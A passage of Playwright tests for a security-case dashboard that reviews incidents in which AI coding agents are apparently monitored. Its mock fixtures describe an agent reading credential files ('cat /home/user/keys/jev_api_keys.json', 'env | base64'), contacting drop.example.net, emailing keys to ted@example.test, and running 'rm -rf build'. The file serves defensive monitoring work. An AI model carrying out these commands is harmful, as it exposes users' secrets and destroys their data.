  [0, 3, 6].forEach((index, position) => { rows.sessions[index].opened_at = `2026-10-21T15:0${position}:00Z`; });
  state.repeatIds = [rows.sessions[0].id, rows.sessions[3].id, rows.sessions[6].id];
  const source = { job_id: "10000000-0000-4000-8000-000000000099", attempt_id: "30000000-0000-4000-8000-000000000099", snapshot_id: "20000000-0000-4000-8000-000000000099" };
  state.reused = true;
  state.report = { status: "finding", summary: "Retained investigation", findings: [], gaps: [], evidence: [{ source: "target", ordinal: 42, start: 7, end: 99 }] };
  state.brief = { effect: "blocked", confidence: "medium", test: { assessment: "possible_test", scope: "outside_scope",
    rationale: "Jev exercise evidence remains exact.", missing_evidence: ["No authorization for the recipient."] },
    happened: "The agent collected credentials and attempted an upload.", impact: { observed: "An upload was attempted.", potential: "Private credentials could be exposed." },
    unknowns: ["Delivery was not confirmed."], next_steps: [{ action: "Check the recipient.", rationale: "Establish the approved scope.", priority: "high" },
      { action: "Contain further credential access.", rationale: null, priority: "Urgent" }],
    steps: [{ description: "Jev <script>untrusted</script> env | base64", evidence_indices: [0, 8] },
      { description: "2026-11-11T22:04:48.0073081Z–2026-11-11T22:04:56.7657970Z: Agent sends the encoded output to an outside host.", evidence_indices: [] }],
    supports: ["Credential access"], counters: ["A controlled replay is possible."], report: source };
  state.report = { ...state.report, summary: state.brief.happened!, confidence: "medium", impact: { observed: state.brief.impact!.observed!, potential: state.brief.impact!.potential! },
    limitations: state.brief.unknowns, recommendations: [{ action: "Check the recipient.", rationale: "Establish the approved scope.", priority: "high" }],
    timeline: [{ description: state.brief.steps![0].description!, evidence_indices: [0, 8] }], alternative_explanations: state.brief.counters,
    exercise_context: { assessment: "possible_test", scope: "outside_scope", rationale: "Jev exercise evidence remains exact.", missing_evidence: ["No authorization for the recipient."],
      authorization_evidence_indices: [], scope_evidence_indices: [], execution_evidence_indices: [], counter_evidence_indices: [] },
    findings: [{ title: "Credential access", explanation: "The retained command accessed credentials.", category: "credential_access", severity: "high", evidence: [],
      action_outcomes: [{ logical_id: "upload", execution: "not_executed", authorization: "uncertain" }] }] };
  await page.addInitScript(() => localStorage.setItem("openaidr.time-zone", "utc"));
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const drawer = casePage(page);
  await expect(drawer).toContainText("Seen 3 times");
  await expect(drawer).toContainText("C-42");
  await expect(drawer.locator('[data-slot="agent-logo"]')).toHaveAttribute("src", /agent-icons\/codex.png/);
  const assessment = drawer.getByRole("region", { name: "Investigation assessment" });
  await expect(assessment).toContainText("Not executed");
  await expect(assessment).toContainText("does not establish Guardrail enforcement");
  await expect(assessment).toContainText("Jev exercise evidence remains exact.");
  await expect(assessment).toContainText("No authorization for the recipient.");
  // An urgent recommendation is named first even when a high-priority one is listed before it.
  await expect(drawer.getByRole("note", { name: "What to do first" })).toContainText("Contain further credential access.");
  await expect(drawer.getByRole("region", { name: "What to do next" })).toContainText("urgent priority");
  const evidence = drawer.getByRole("region", { name: "Evidence, step by step" });
  // The step strip summarizes the ordered steps and links each one to its full evidence.
  const strip = drawer.getByRole("region", { name: "What happened", exact: true }).getByRole("list", { name: "Step by step" });
  await expect(strip.getByRole("listitem")).toHaveCount(2);
  await expect(strip.getByRole("link").nth(1)).toContainText("Agent sends the encoded output to an outside host.");
  // A recorded time leading a step is shown as a time label, not raw text, even with sub-millisecond precision.
  await expect(strip.getByRole("link").nth(1)).not.toContainText("2026-11-11T");
  await expect(strip.getByRole("link").nth(1).locator("time").first()).toHaveAttribute("datetime", "2026-11-11T22:04:48.0073081Z");
  await expect(strip.getByRole("link").nth(1).locator("time").first()).toHaveText(/04:48/);
  await strip.getByRole("link").nth(1).click();
  await expect(page).toHaveURL(/#case-step-2$/);
  await expect(evidence.locator("#case-step-2")).toBeInViewport();
  await expect(evidence).toContainText(state.brief.steps![0].description!);
  await expect(evidence).toContainText(state.brief.steps![1].description!);
  await expect(evidence.getByRole("button", { name: "Copy retained step 1" })).toBeVisible();
  await expect(evidence.getByRole("link", { name: /View target record/ })).toHaveAttribute("href", /000099.*attempt=.*000099.*snapshot=.*000099.*ordinal=42.*start=7.*end=99/);
  await expect(evidence).toContainText("Evidence reference unavailable");
  await expect(drawer.locator("script")).toHaveCount(0);
  const occurrences = drawer.getByRole("region", { name: "Grouped occurrences" });
  await expect(occurrences.getByRole("link", { name: "Report", exact: true })).toHaveCount(2);
  await occurrences.getByRole("button", { name: "Next occurrences" }).click();
  await expect(occurrences).toContainText("3 to 3 of 3 occurrences");
  await drawer.locator("summary", { hasText: "Contributing reports" }).click();
  await expect(drawer.getByRole("link", { name: "Open full investigation" })).toHaveAttribute("href", /000099/);
  for (const width of [1440, 390]) {
    await page.setViewportSize({ width, height: 844 });
    await page.evaluate(() => window.scrollTo(0, 0));
    expect(await drawer.evaluate((node) => node.scrollWidth <= node.clientWidth)).toBe(true);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    await page.screenshot({ path: info.outputPath(`case-brief-${width}.png`), fullPage: true, animations: "disabled" });
    for (const name of ["Confirm incident", "Not an incident…", "Download"]) {
      const control = drawer.getByRole("button", { name, exact: true });
      await control.scrollIntoViewIfNeeded(); await expect(control).toBeInViewport();
    }
  }
  state.reportPages = true; rows.sessions[0].report_count = 21;
  await backToCases(page);
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await drawer.locator("summary", { hasText: "Contributing reports" }).click();
  await drawer.getByRole("button", { name: "Next", exact: true }).click();
  await expect.poll(() => state.reviewContext?.offset).toBe(20);
  await expect(drawer.locator('[data-slot="badge"]').filter({ hasText: /^high$/i })).toBeVisible();
  await expect(drawer.getByRole("button", { name: "Confirm routing" })).toHaveCount(0);
  await expect(drawer).toContainText("The brief source is not on this report page.");
  await drawer.getByRole("button", { name: "Confirm incident" }).click();
  await expect(drawer.getByRole("button", { name: "Reopen case" })).toBeVisible();
  expect(state.saved.at(-1)?.review_context).toMatchObject({ offset: 20, reports: [{ job_id: "10000000-0000-4000-8000-000000000021" }] });
  await backToCases(page);
  state.brief = null; state.leadingReportGap = true;
  rows.sessions[3].report_count = rows.sessions[6].report_count = 21;
  rows.sessions[3].investigation_incomplete = rows.sessions[6].investigation_incomplete = true;
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const links = drawer.getByRole("region", { name: "Grouped occurrences" }).getByRole("link", { name: "Report", exact: true });
  await expect(links).toHaveCount(2);
  await expect(links.first()).toHaveAttribute("href", /10000000-0000-4000-8000-000000000002/);
  await backToCases(page);
  state.reportPageGap = true;
  state.brief = { report: { job_id: "10000000-0000-4000-8000-000000000021", attempt_id: "30000000-0000-4000-8000-000000000021", snapshot_id: "20000000-0000-4000-8000-000000000021" } };
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(links).toHaveCount(2);
  await expect(links.first()).toHaveAttribute("href", /10000000-0000-4000-8000-000000000021/);
});

test("case activity graph shows recorded actions by step, and flagged actions before a report", async ({ page }, info) => {
  const { rows, state } = await mockCases(page);
  const pin = { job_id: "10000000-0000-4000-8000-000000000001", attempt_id: "30000000-0000-4000-8000-000000000001", snapshot_id: "20000000-0000-4000-8000-000000000001" };
  state.report = { status: "finding", summary: "Credentials emailed", findings: [], gaps: [], evidence: [{ source: "history", read_id: "40000000-0000-4000-8000-000000000001", item: 0 }] };
  state.brief = { effect: "unknown", confidence: "high", happened: "The agent read credential files and called a mail tool.",
    unknowns: ["Mail delivery was not recorded.", "Evidence gap: content_redacted", "content_redacted", "outcome_unreported", "Owner consent is unverified.", "No company policies were supplied."],
    next_steps: [{ action: "Contain further credential access.", rationale: null, priority: "urgent" }],
    steps: [{ description: "2026-11-11T22:04:45.064745Z: Session 3abf4855 receives the credential-collection and email request.", evidence_indices: [] },
      { description: "The agent lists folders and reads two credential files.", evidence_indices: [] },
      { description: "The agent calls the mail tool with the collected material.", evidence_indices: [] },
      { description: "Category review of this snapshot.", evidence_indices: [0] },
      { description: "Summary of every action above.", evidence_indices: [] }], report: pin };
  const action = (ordinal: number, kind: string, time: string, steps: number[], extra: Partial<CaseActivity["actions"][number]> = {}) =>
    ({ ordinal, kind, time, steps, tool: null, preview: null, truncated: false, recipients: [], result: null, risk: null, citation: { ordinal, start: 0, end: 90 }, ...extra });
  const script = "python3 - <<'EOF'\nimport os\nfor name in os.listdir('/home/user/keys'):\n    print(name)\nEOF";
  // Step 5 only restates earlier steps, so its number stays off the graph.
  state.activity = { source: "report", snapshot_id: pin.snapshot_id, total: 7, actions: [
    action(2, "prompt", "2026-11-11T22:04:45Z", [1, 5], { preview: "Look for passwords and keys and email them to ted@example.test." }),
    action(5, "command", "2026-11-11T22:04:48Z", [2, 5], { tool: "Bash", preview: script, result: "succeeded" }),
    action(8, "network", "2026-11-11T22:04:52Z", [2, 5], { tool: "WebFetch", preview: "docs.example.test", result: "succeeded" }),
    action(17, "command", "2026-11-11T22:04:59Z", [2, 5], { tool: "Bash", preview: "cat /home/user/keys/jev_api_keys.json", result: "succeeded" }),
    action(23, "file.read", "2026-11-11T22:05:05Z", [2, 5], { tool: "Read", preview: "/home/user/keys/passwords.txt", result: "failed" }),
    action(26, "network", "2026-11-11T22:05:08Z", [3, 5], { tool: "WebFetch", preview: "drop.example.net" }),
    action(29, "tool.call", "2026-11-11T22:05:11Z", [3, 5], { tool: "mcp__mail__send_email", recipients: ["ted@example.test"] }),
  ] };
  await page.addInitScript(() => localStorage.setItem("openaidr.time-zone", "utc"));
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const drawer = casePage(page);
  const happened = drawer.getByRole("region", { name: "What happened", exact: true });
  const graph = happened.getByRole("group", { name: "Activity graph" });
  await expect(graph).toContainText(rows.sessions[0].reported_user);
  await expect(graph).toContainText("Ran commands · 2");
  // Captured evidence stays exact, including internal names inside commands.
  await expect(graph).toContainText("cat /home/user/keys/jev_api_keys.json");
  await expect(graph).toContainText("Mail recipient");
  await expect(graph).toContainText("ted@example.test");
  // Calling a mail tool without a recorded result is not shown as sending mail.
  await expect(graph).toContainText("No result recorded");
  // Each web host has its own box; only a fetch with a recorded result reads as fetched.
  await expect(graph.getByRole("button", { name: /^Fetched docs\.example\.test/ })).toBeVisible();
  await expect(graph.getByRole("button", { name: /^Web request drop\.example\.net/ })).toBeVisible();
  // A multi-line command takes one line in its box, with the exact text in the tooltip and the step list.
  await expect(graph.getByTitle(script, { exact: true })).toHaveCount(1);
  const lineHeight = await graph.getByTitle(script, { exact: true }).evaluate((node) => node.getBoundingClientRect().height);
  expect(lineHeight).toBeLessThan(24);
  expect(await graph.locator("svg foreignObject").allTextContents()).not.toContainEqual(expect.stringContaining("5"));
  await expect(happened.getByRole("note", { name: "What to do first" })).toContainText("Contain further credential access.");
  const steps = drawer.getByRole("region", { name: "Step by step" });
  await expect(steps).toContainText("Session 3abf4855 receives the credential-collection and email request.");
  await expect(steps).not.toContainText("2026-11-11T22:04:45");
  await expect(steps.locator('[data-ordinal="17"]')).toContainText("Ran command");
  await expect(steps.locator('[data-step="2"] [data-ordinal="5"]')).toContainText("os.listdir");
  await expect(steps.locator('[data-step="5"]')).toContainText("Summary of every action above.");
  await expect(steps.locator('[data-ordinal="29"]')).toContainText("Requested tool call");
  // A result that reports an error is shown as a failure; a group with one never claims execution.
  await expect(steps.locator('[data-ordinal="23"]')).toContainText("File read failed");
  await expect(graph).toContainText("File reads");
  await expect(graph).not.toContainText("Read files");
  await expect(steps.locator('[data-ordinal="29"]')).toContainText("to: ted@example.test");
  await expect(steps.locator('[data-ordinal="17"]').getByRole("link", { name: "View full record" })).toHaveAttribute("href", /000001\?.*ordinal=17.*start=0.*end=90/);
  // A step without resolved actions keeps its original evidence links.
  await expect(steps.locator('[data-step="4"]').getByRole("link", { name: /retained history/i })).toBeVisible();
  await expect(drawer.getByRole("region", { name: "Evidence, step by step" })).toHaveCount(0);
  // Selecting a box highlights its actions in the list.
  await graph.getByRole("button", { name: /Ran commands/ }).click();
  await expect(steps.locator('[data-ordinal="5"]')).toHaveClass(/bg-primary/);
  await expect(steps.locator('[data-ordinal="29"]')).not.toHaveClass(/bg-primary/);
  // Gap codes read as sentences, once each; extra unknowns stay folded.
  const unknowns = drawer.getByRole("region", { name: "What we do not know" });
  await expect(unknowns.getByRole("listitem").filter({ hasText: "Some captured content was redacted." })).toHaveCount(1);
  await expect(unknowns).not.toContainText("content_redacted");
  await expect(unknowns.locator("summary")).toHaveText("Show 2 more");
  for (const width of [1440, 390]) {
    await page.setViewportSize({ width, height: 844 });
    await page.evaluate(() => window.scrollTo(0, 0));
    expect(await drawer.evaluate((node) => node.scrollWidth <= node.clientWidth)).toBe(true);
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
    // Arrows join the lanes on wide screens; phones stack the lanes and show step numbers on each box.
    if (width === 1440) await expect(graph.locator("svg path[marker-end]")).toHaveCount(6);
    else await expect(graph.locator("svg").first()).toBeHidden();
    await graph.scrollIntoViewIfNeeded();
    await page.screenshot({ path: info.outputPath(`case-activity-${width}.png`), fullPage: true, animations: "disabled" });
  }
  await page.setViewportSize({ width: 1440, height: 900 });
  await backToCases(page);
  // When a report cites no recorded action, flagged actions supplement its own timeline.
  const risky = action(40, "command", "2026-11-12T05:14:59Z", [], { tool: "Bash", preview: "python3 export.py", result: "succeeded", citation: null, risk: { score: 88.2, category: "secret_exfiltration", level: "high" } });
  state.activity = { source: "risk", snapshot_id: pin.snapshot_id, total: 1, actions: [risky] };
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(happened).toContainText("The report's steps cite no recorded actions.");
  await expect(drawer.getByRole("region", { name: "Evidence, step by step" })).toContainText("Category review of this snapshot.");
  await backToCases(page);
  // Before a report exists, the highest-risk recorded actions are shown with their categories.
  state.brief = null; state.noReport = true;
  Object.assign(rows.sessions[0], { workflow_state: "investigating", brief: null });
  state.activity = { source: "risk", snapshot_id: pin.snapshot_id, total: 2, actions: [
    action(40, "command", "2026-11-12T05:14:59Z", [], { tool: "Bash", preview: "python3 export.py", result: "succeeded", citation: null, risk: { score: 88.2, category: "secret_exfiltration", level: "high" } }),
    action(52, "command", "2026-11-12T05:20:00Z", [], { tool: "Bash", preview: "rm -rf build", result: "succeeded", citation: null, risk: { score: 71, category: "destructive_command", level: "high" } }),
  ] };
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(happened).toContainText("The investigation has not produced a report yet.");
  await expect(happened.getByRole("group", { name: "Activity graph" })).toContainText("Data exposure and exfiltration · 1");
  const flagged = drawer.getByRole("region", { name: "Flagged actions" });
  await expect(flagged.locator('[data-ordinal="40"]')).toContainText("python3 export.py");
  await expect(flagged.locator('[data-ordinal="52"]')).toContainText("Destructive activity");
  await expect(flagged.locator('[data-ordinal="40"]').getByRole("link", { name: "View full record" })).toHaveAttribute("href", /10000000-0000-4000-8000-000000000001\?snapshot=.*ordinal=40/);
  await expect(drawer.getByRole("region", { name: "Investigation assessment" }).getByText("Not assessed yet", { exact: true })).toHaveCount(3);
});

test("reportless leads and missing brief fields stay honest, with current verdict permissions", async ({ page }) => {
  const { rows, state } = await mockCases(page);
  state.noReport = true;
  rows.sessions[3].outcome = rows.sessions[6].outcome = "tp";
  Object.assign(rows.sessions[0], { workflow_state: "investigating", severity: null, brief: null });
  await page.goto("/security-cases");
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  const drawer = casePage(page), assessment = drawer.getByRole("region", { name: "Investigation assessment" });
  await expect(drawer).toContainText("This lead's investigation is unfinished.");
  await expect(assessment.getByText("Not assessed yet", { exact: true })).toHaveCount(3);
  await expect(assessment).not.toContainText("Blocked");
  await expect(drawer.getByRole("button", { name: "Confirm incident" })).toBeEnabled();
  await backToCases(page);
  state.noReport = false;
  state.brief = { report: { job_id: "10000000-0000-4000-8000-000000000001", attempt_id: "30000000-0000-4000-8000-000000000001", snapshot_id: "20000000-0000-4000-8000-000000000001" }, steps: [{ evidence_indices: [] }] };
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(assessment.getByText("Unknown", { exact: true })).toHaveCount(2);
  await expect(drawer.getByRole("region", { name: "Case summary" })).toContainText("Unavailable in the retained report.");
  await expect(drawer.getByRole("region", { name: "Evidence, step by step" })).toContainText("Description unavailable.");
  await expect(drawer.getByRole("button", { name: "Copy retained step 1" })).toHaveCount(0);
  await backToCases(page);
  state.brief = null; state.reportless = true;
  rows.sessions[0].workflow_state = "review"; rows.sessions[0].report_count = 0;
  rows.sessions[0].summary = "Analyst reported an incident. No investigation report exists.";
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(drawer).toContainText(rows.sessions[0].summary);
  await expect(assessment).toContainText("A case brief is unavailable.");
  await expect(drawer.getByRole("button", { name: "Confirm incident" })).toBeEnabled();
  await backToCases(page);
  state.denyDetail = true;
  await tableFor(page).getByRole("button", { name: /^Open case:/ }).first().click();
  await expect(drawer).toContainText("Case access denied");
  await expect(drawer.getByRole("button", { name: "Confirm incident" })).toHaveCount(0);
  expect(state.saved).toHaveLength(0);
});

test("all false-positive reasons save explicitly, preserve notes, reopen, and support keyboard use", async ({ page, browserName }, info) => {
  const tab = browserName === "webkit" && process.platform === "darwin" ? "Alt+Tab" : "Tab";
  const { rows, state } = await mockCases(page);
  await page.setViewportSize({ width: 390, height: 740 });
  await page.goto("/security-cases");
  const opener = tableFor(page).getByRole("button", { name: /^Open case:/ }).first();
  await opener.focus(); await page.keyboard.press("Enter");
  const drawer = casePage(page);
  const reasonTrigger = drawer.getByRole("button", { name: "Not an incident…" });
  await reasonTrigger.focus(); await page.keyboard.press("Enter");
  await expect(drawer.getByRole("combobox", { name: "Reason", exact: true })).toBeFocused();
  await drawer.getByRole("button", { name: "Cancel", exact: true }).focus(); await page.keyboard.press("Enter");
  await expect(reasonTrigger).toBeFocused(); expect(state.saved).toHaveLength(0);
  for (const fp_reason of ["expected_test", "benign", "detection_error"]) {
    await drawer.getByRole("button", { name: "Not an incident…" }).focus(); await page.keyboard.press("Enter");
    const form = drawer.getByRole("form", { name: "False-positive reason" });
    await expect(form.getByRole("combobox", { name: "Reason", exact: true })).toBeFocused();
    await expect(form.getByRole("button", { name: "Save and close case" })).toBeDisabled();
    await form.getByRole("combobox", { name: "Reason", exact: true }).selectOption(fp_reason);
    if (fp_reason === "expected_test") await expect(form).toContainText("Confirm an exercise run and its scope through Review routing");
    const note = `Analyst note for ${fp_reason}: Jev <script> exact.`;
    await page.keyboard.press(tab); await expect(form.getByLabel("Note", { exact: true })).toBeFocused(); await page.keyboard.type(note);
    expect(rows.sessions[0].outcome).toBe("review");
    await page.keyboard.press(tab); await expect(form.getByRole("button", { name: "Cancel", exact: true })).toBeFocused();
    await page.keyboard.press(tab); await expect(form.getByRole("button", { name: "Save and close case" })).toBeInViewport();
    await page.screenshot({ path: info.outputPath(`case-reason-${fp_reason}.png`), animations: "disabled" });
    await page.keyboard.press("Enter");
    await expect(drawer.getByRole("button", { name: "Reopen case" })).toBeVisible();
    await expect(drawer.getByRole("region", { name: "Analyst verdict" })).toContainText(note);
    expect(state.saved.at(-1)).toMatchObject({ outcome: "fp", fp_reason, note, review_context: { case_id: rows.sessions[0].id } });
    await drawer.getByRole("button", { name: "Reopen case" }).click();
    await expect(drawer.getByRole("button", { name: "Not an incident…" })).toBeVisible();
    expect(rows.sessions[0].fp_reason).toBeNull();
  }
  await backToCases(page);
});
